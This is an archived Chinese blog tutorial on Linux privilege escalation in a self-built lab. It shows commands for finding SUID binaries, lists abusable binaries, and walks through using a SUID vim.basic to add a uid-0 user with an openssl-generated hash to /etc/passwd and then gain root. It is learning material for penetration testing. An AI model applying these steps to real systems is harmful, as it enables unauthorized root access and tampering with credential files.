---
title: Linux提权汇总
author: Chimedal
blog_name: Chimedal
blog_url: https://chimedal.github.io/
source_url: https://chimedal.github.io/2024/09/22/Linux%E6%8F%90%E6%9D%83
published_at: '2024-09-22'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Penetration
summary: 最近在接触渗透，发现提权是一项必不可少的内容，特新建一篇记录使用过的提权方法 使用suid vim.basic文件实现提权要求：vim.basic文件有suid权限 chmod u+s /usr/bin/vim.basic可以设置
  先adduser test1一个普通权限用户,开始提权！ 通过以下命令可以找到存在sui...
license: 版权归原作者所有
content_hash: sha256:fe2420022818ce7a1ecdb374e4554dc3638e30cbeaba608c2631643b2ca9e422
---

> **原文标题**：Linux提权汇总
> **作者 / 博客**：Chimedal（[Chimedal](https://chimedal.github.io/)）
> **原文链接**：<https://chimedal.github.io/2024/09/22/Linux%E6%8F%90%E6%9D%83>
> **发布日期**：2024-09-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

最近在接触渗透，发现提权是一项必不可少的内容，特新建一篇记录使用过的提权方法

# 使用suid vim.basic文件实现提权

要求：vim.basic文件有suid权限

`chmod u+s /usr/bin/vim.basic`可以设置

先`adduser test1`一个普通权限用户,开始提权！

通过以下命令可以找到存在suid权限的文件

```iseeu
find / -user root -perm -4000 -print 2>/dev/null #常用
find / -perm -u=s -type f 2>/dev/null
find / -user root -perm -4000 -exec ls -ldb {} \；
```

可用于提权的文件有

> nmap
> vim
> find
> bash
> more
> less
> nano
> cp

利用vim提权的思路是修改`etc/passwd`文件，为自己添加一个有`root`权限的用户

passwd文件用户格式为：`用户名:密码:uid:gid:注释:home目录:用户的shell`

这边可以看看root用户的格式`root:x:0:0:root:/root:/bin/bash` （密码这部分之所以是x，是因为真正的密码存在/etc/shadow文件里）

生成密码：用`openssl passwd -1 –salt asd 123` （这里是-1（数字1）不是L）

![](./images/01.webp)

直接写在passwd文件里面,`toor:$1$asd$sTMDZlRI6L.jJEw2I.3×8.:0:0:root:/toor:/bin/bash`

用`vim /etc/passwd`可以修改，但是在保存是会出现E212，无法保存，提示我们没有权限修改这个

这时应该用之前find找到的vim.basic文件运行，这个程序是有suid权限的

```iseeu
vim.basic /etc/passwd
```

用这个打开，然后修改文件，就可以成功保存

`su toor`切换，密码`123`，再`id`查看一下权限,成功提权
